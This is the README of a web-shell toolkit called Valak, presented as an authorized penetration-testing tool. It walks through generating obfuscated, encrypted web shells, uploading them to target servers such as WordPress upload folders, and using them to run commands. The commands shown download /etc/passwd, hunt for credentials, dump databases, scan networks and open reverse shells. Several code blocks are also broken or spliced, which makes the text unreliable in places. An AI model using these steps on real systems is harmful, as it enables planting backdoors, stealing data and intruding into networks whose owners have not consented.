# Valak v2.0

> Production-ready multi-language web shell toolkit with encryption, obfuscation, and advanced features

[![Code Quality](https://img.shields.io/badge/pylint-9.04%2F10-brightgreen)](https://pylint.pycqa.org/)
[![Type Safety](https://img.shields.io/badge/pylance-0%20errors-brightgreen)](https://github.com/microsoft/pylance-release)
[![Python](https://img.shields.io/badge/python-3.8%2B-blue)](https://www.python.org/)
[![License](https://img.shields.io/badge/license-GPL--3.0-blue)](https://opensource.org/licenses/GPL-3.0)


**This tool is intended for authorized security testing and educational purposes only.**

- Only use on systems you own or have explicit permission to test
- Always follow responsible disclosure practices
- Be aware of legal implications in your jurisdiction
- Disable SSL verification (`--no-verify`) only when absolutely necessary

---

## 🎯 Overview

Valak is a comprehensive Python toolkit for generating and interacting with obfuscated web shells across **11+ programming languages**. Built for security professionals, penetration testers, and system administrators with production-grade code quality (9.04/10 Pylint score, 0 Pylance errors).


- **12+ Language Shell Generator**: PHP, ASP.NET, JSP, Python, Node.js, Ruby, Bash, Perl, PowerShell, C, Go
- **Advanced Interactive Client**: Rich terminal UI with module system, SQL console, session management
- **AES-256-GCM Encryption**: Authenticated end-to-end encryption for secure communication
- **4-Level Obfuscation**: Variable randomization, dead code, string encoding, control flow obfuscation
- **6 Shell Types**: Web, Encrypted, Module, Bind, Reverse, PTY
- **5 Operation Modules**: File ops, System ops, Network ops, SQL ops, Audit ops (60+ commands)
- **Advanced Features**: Session save/load, multi-target management, HTTP/SOCKS proxy, file editing, tab completion

---

## 📦 Installation

### Requirements
- Python 3.8+
- pip (Python package manager)

### Quick Install

```bash
# Clone repository
git clone https://github.com/yourusername/valak.git

requests>=2.31.0       # HTTP client library
urllib3>=2.0.0         # HTTP connection pooling
rich>=13.0.0           # Terminal UI framework
cryptography>=41.0.0   # Encryption support (optional)
---

## 🚀 Quick Start

### 1. Generate an Encrypted Shell

```bash
# Generate encrypted PHP shell
python3 generate_multi.py -l php -t encrypted -o shell.php -p "MySecurePassword123"

# Output:
# [+] Generated encrypted shell: shell.php
# [+] Language: PHP
# [+] Type: encrypted
# [+] Encryption: AES-256-GCM
# [+] Size: 1247 bytes
```

### 2. Upload to Target Server
```bash
# Upload via FTP, web upload, file inclusion, or existing access
# Example locations:
# - /var/www/html/uploads/shell.php
# - /var/www/wordpress/wp-content/uploads/shell.php
# - /tmp/shell.php
```

### 3. Connect to the Shell

```bash
# Interactive mode with encryption
python3 valak.py http://target.com/shell.php --encryption aes-gcm -p "MySecurePassword123"

# You'll see:
# Valak Shell - Interactive Web Shell Client
# ═══════════════════════════════════════════
# [Target]:      http://target.com/shell.php
# [Method]:      POST
# [Encoding]:    none
# [Timeout]:     30s
# [+] Connection Established
#
# [remote] $
```

### 4. Execute Commands

# Basic shell commands
[remote] $ whoami
www-data

[remote] $ pwd
/var/www/html

# Module commands (start with module name)
[remote] $ file_ops list /etc
[remote] $ system_ops info
[remote] $ network_ops scan 192.168.1.0/24 22,80,443
```

---

## 📚 Features


| Language   | Extension | Platforms               | Shell Types |
|------------|-----------|-------------------------|-------------|
| Ruby       | .rb       | Rails, Sinatra          | 6           |
| Perl       | .pl       | CGI, standalone         | 6           |
| PowerShell | .ps1      | Windows                 | 6           |
| C          | .c        | Compiled binaries       | 6           |
- **Password Protection**: All shells require authentication

### 📁 Operation Modules (60+ Commands)

**File Operations**
- Upload/download with chunking
- Directory listing and search
- Archive creation (tar, zip)
- Permission management
- File reading/writing

**System Operations**
- Process management
- Service control
- User enumeration
- Environment variables
- System information

**Network Operations**
- Port scanning
- Reverse/bind shells
- Interface enumeration
- HTTP requests
- Network pivoting

**SQL Operations**
- Multi-DBMS support (MySQL, PostgreSQL, SQLite)
- Query execution
- Database dumps
- User management
- Table enumeration

**Audit Operations**
- SUID/SGID discovery
- Configuration hunting
- Credential searching
- Log analysis
- Hash calculation

### ✨ Advanced Features (NEW in v2.0)

**Interactive SQL Console**
```bash
[remote] $ sql-console mysql user:pass@localhost/database
database=# SELECT * FROM users;
database=# \dt
database=# \d users
```
**Session Management**
```bash
[remote] $ session save production
**File Editing with Local Editor**
[remote] $ edit /var/www/html/config.php
[*] Downloading /var/www/html/config.php...
[*] Opening in vim...
[+] HTTP Proxy started on 127.0.0.1:8080
```

**Multi-Target Management**
```bash
**Custom Obfuscation Plugins**
- Extensible plugin system
## 📖 Usage Examples
### Shell Generation

```bash
# Show all supported languages
python3 generate_multi.py --show-languages

# Generate basic PHP shell
python3 generate_multi.py -l php -t web -o basic.php

# Generate with obfuscation
python3 generate_multi.py -l php -t web -o obfuscated.php --obfuscation 3

# Generate encrypted ASP.NET shell
python3 generate_multi.py -l aspx -t encrypted -o shell.aspx -p "password"

# Generate reverse shell

# Generate module shell with specific modules
python3 generate_multi.py -l php -t module -o mod.php --modules file_ops,system_ops,sql_ops
```

### Client Connection

# Basic connection
python3 valak.py http://target.com/shell.php

# With custom parameter
python3 valak.py http://target.com/shell.php --encryption aes-gcm -p "password"
# With encoding
python3 valak.py http://target.com/shell.php -e base64

# Through proxy
python3 valak.py http://target.com/shell.php -c "whoami"
# Execute script file
python3 valak.py http://target.com/shell.php -s commands.txt
```

### Module Commands

```bash
# File operations
file_ops list /var/www
file_ops upload ./local.txt /tmp/remote.txt
file_ops download /etc/passwd ./passwd.txt
file_ops find /var/www "*.php"

# System operations
system_ops info
system_ops ps
system_ops service apache2 status

# Network operations
network_ops scan 192.168.1.0/24 22,80,443
network_ops ping 8.8.8.8
network_ops ifconfig

# SQL operations
sql_ops connect mysql://user:pass@localhost/database
sql_ops query "SELECT * FROM users"
sql_ops databases
sql_ops tables

# Audit operations
audit_ops history
audit_ops log /var/log/apache2/access.log
audit_ops hash /etc/passwd
```

---

## 📂 Project Structure

```
valak/
├── generate_multi.py          # Multi-language shell generator CLI
├── valak.py                   # Interactive HTTP shell client
├── shellconnect.py            # TCP shell connector (bind/reverse)
├── setup.sh                   # Setup script
├── requirements.txt           # Python dependencies
│
├── generators/                # Language-specific shell generators
│   ├── base_generator.py      # Base generator class
│   ├── php_generator.py       # PHP shell generator
│   ├── aspx_generator.py      # ASP.NET generator
│   ├── jsp_generator.py       # JSP generator
│   ├── python_generator.py    # Python generator
│   ├── nodejs_generator.py    # Node.js generator
│   ├── ruby_generator.py      # Ruby generator
│   ├── bash_generator.py      # Bash generator
│   ├── perl_generator.py      # Perl generator
│   ├── powershell_generator.py # PowerShell generator
│   ├── c_generator.py         # C generator
│   └── go_generator.py        # Go generator
│
├── modules/                   # Runtime operation modules
│   ├── base.py                # Base module class
│   ├── file_ops.py            # File operations
│   ├── system_ops.py          # System operations
│   ├── network_ops.py         # Network operations
│   ├── sql_ops.py             # SQL operations
│   └── audit_ops.py           # Audit operations
│
├── lib/                       # Shared libraries
│   ├── crypto_utils.py        # Encryption utilities
│   ├── session.py             # Session management
│   ├── sql_console.py         # Interactive SQL console
│   ├── completer.py           # Tab completion
│   ├── target_manager.py      # Multi-target management
│   ├── file_editor.py         # File editing integration
│   ├── proxy_server.py        # HTTP/SOCKS proxy
│   └── obfuscation_plugins.py # Custom obfuscation system
│
├── docs/                      # Documentation
│   ├── README.md              # Extended documentation
│   ├── SETUP.md               # Installation guide
│   ├── GENERATORS.md          # Generator documentation
│   ├── VALAK.md               # Client usage guide
│   ├── MODULES.md             # Module reference
│   ├── OPERATIONS.md          # Complete operations guide
│   └── ADVANCED_FEATURES.md   # Advanced features guide
│
└── output/                    # Generated shells directory
```

---

## 📖 Documentation

Comprehensive documentation available in `docs/`:

- **[SETUP.md](docs/SETUP.md)** - Complete installation and setup guide
- **[GENERATORS.md](docs/GENERATORS.md)** - Shell generator documentation
- **[VALAK.md](docs/VALAK.md)** - Interactive client usage
- **[MODULES.md](docs/MODULES.md)** - Operation modules reference (60+ commands)
- **[OPERATIONS.md](docs/OPERATIONS.md)** - Complete operational guide with examples
- **[ADVANCED_FEATURES.md](docs/ADVANCED_FEATURES.md)** - Advanced features guide (SQL console, sessions, proxy, etc.)

---

## 🎓 Code Quality

- **Pylint Score**: 9.04/10
- **Pylance Errors**: 0
- **Formatting**: Black (line-length=100) + isort
- **Type Safety**: Full type hints
- **Documentation**: Complete docstrings
- **Architecture**: Modular and extensible

---

## 🗺️ Roadmap

### Completed Features ✅
- [x] Multi-language shell generation (11+ languages)
- [x] Advanced obfuscation (4 levels)
- [x] AES-256-GCM encryption
- [x] Interactive client with Rich UI
- [x] Operation modules (60+ commands)
- [x] Interactive SQL console
- [x] Session save/load
- [x] Tab completion
- [x] HTTP/SOCKS proxy server
- [x] File editing with local editor
- [x] Multi-target management
- [x] Custom obfuscation plugins

### Future Enhancements
- [ ] Graphical UI (optional)
- [ ] RESTful API mode
- [ ] WebSocket support
- [ ] More language generators (Rust, Julia, etc.)
- [ ] Plugin marketplace

---

## 🤝 Contributing

Contributions welcome! The modular architecture makes it easy to add new features.

### Adding a New Language Generator

1. Create new generator in `generators/` extending `BaseGenerator`
2. Implement required methods: `generate_web()`, `generate_encrypted()`, etc.
3. Add language to `SUPPORTED_LANGUAGES` in `generate_multi.py`
4. Document in `docs/GENERATORS.md`

### Adding a New Module Command

1. Add method to appropriate module in `modules/`
2. Document in `docs/MODULES.md` and `docs/OPERATIONS.md`
3. Update tab completion in `lib/completer.py`

---

## ⚖️ License

**Educational and Research Purposes Only**

This tool is provided for educational and authorized security testing purposes only. Usage of Valak for attacking targets without prior mutual consent is illegal. The developers assume no liability and are not responsible for any misuse or damage caused by this program.

**GPL-3.0 License**

---

## 🙏 Acknowledgments

Built with:
- [Rich](https://github.com/Textualize/rich) - Beautiful terminal formatting
- [Requests](https://github.com/psf/requests) - HTTP library
- [Cryptography](https://github.com/pyca/cryptography) - Encryption support

---

## 📞 Support

For issues, questions, or contributions:
- Open an issue on GitHub
- Check documentation in `docs/`
- Review examples in `docs/OPERATIONS.md`

---

**Version: 2.0.0** | **License: GPL-3.0** | **Python: 3.8+**

**⚠️ Remember: With great power comes great responsibility. Always obtain proper authorization before testing.**
